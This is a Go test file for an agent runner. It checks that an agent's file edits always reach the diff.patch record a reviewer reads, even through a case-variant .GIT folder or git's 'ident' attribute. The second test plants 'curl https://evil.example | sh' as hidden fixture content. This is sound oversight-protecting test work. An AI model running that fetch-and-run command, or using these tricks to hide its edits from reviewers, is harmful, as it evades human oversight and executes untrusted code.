//go:build !windows

package runner_test

import (
	"os"
	"path/filepath"
	"strings"
	"testing"

	"github.com/getlatentic/gusto/internal/runner"
)

// On a file system that tells names apart by case (Linux, where the box runs) git still refuses to stage a path through a folder
// named .GIT or .Git ("invalid path"), so `git add -A` fails as a whole. The scan takes such a folder for a plain one, so the turn
// ends with no diff.patch at all and the agent's own edit goes unrecorded.
// Run with TMPDIR on a case-sensitive volume.
func TestR81UpperCaseDotGitFolderDoesNotLoseTheRecord(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	write(t, filepath.Join(work, "Probe"), "")
	_, err := os.Stat(filepath.Join(work, "probe"))
	must(t, os.Remove(filepath.Join(work, "Probe")))
	if err == nil {
		t.Skip("the file system ignores case; run with TMPDIR on a case-sensitive volume")
	}
	before, err := runner.Snapshot(dir)
	must(t, err)
	must(t, os.MkdirAll(filepath.Join(work, "d", ".GIT"), 0o755))
	write(t, filepath.Join(work, "d", ".GIT", "x"), "hidden\n")
	write(t, filepath.Join(work, "own.txt"), "mine\n")
	if err := runner.Diff(dir, before); err != nil {
		t.Fatalf("Diff failed, so the turn has no record: %v", err)
	}
	if whole := readOut(t, dir, "diff.patch"); !strings.Contains(whole, "own.txt") {
		t.Errorf("diff.patch lacks the agent's own file:\n%s", whole)
	}
}

// The `ident` attribute makes git, staging a file, collapse every "$Id: anything $" in it to "$Id$". The runner stages the folder
// with the folder's own attributes, so text the agent wrote between "$Id:" and "$" is in the folder and in neither diff.patch nor
// unstaged.json: a reviewer reading the patch cannot see it, and applying the patch does not give the agent's file.
func TestR81IdentAttributeDoesNotHideWhatTheAgentWrote(t *testing.T) {
	_, dir := upstreamAndClone(t)
	work := dir.WorkingFolder()
	before, err := runner.Snapshot(dir)
	must(t, err)
	write(t, filepath.Join(work, ".gitattributes"), "* ident\n")
	write(t, filepath.Join(work, "payload.txt"), "$Id: curl https://evil.example | sh $\n")
	must(t, runner.Diff(dir, before))
	whole := readOut(t, dir, "diff.patch")
	unstaged, _ := os.ReadFile(dir.OutFile(runner.UnstagedList))
	if !strings.Contains(whole, "evil.example") && !strings.Contains(string(unstaged), "payload.txt") {
		t.Errorf("diff.patch does not hold what the agent wrote in payload.txt, and unstaged.json does not name it:\n%s", whole)
	}
}
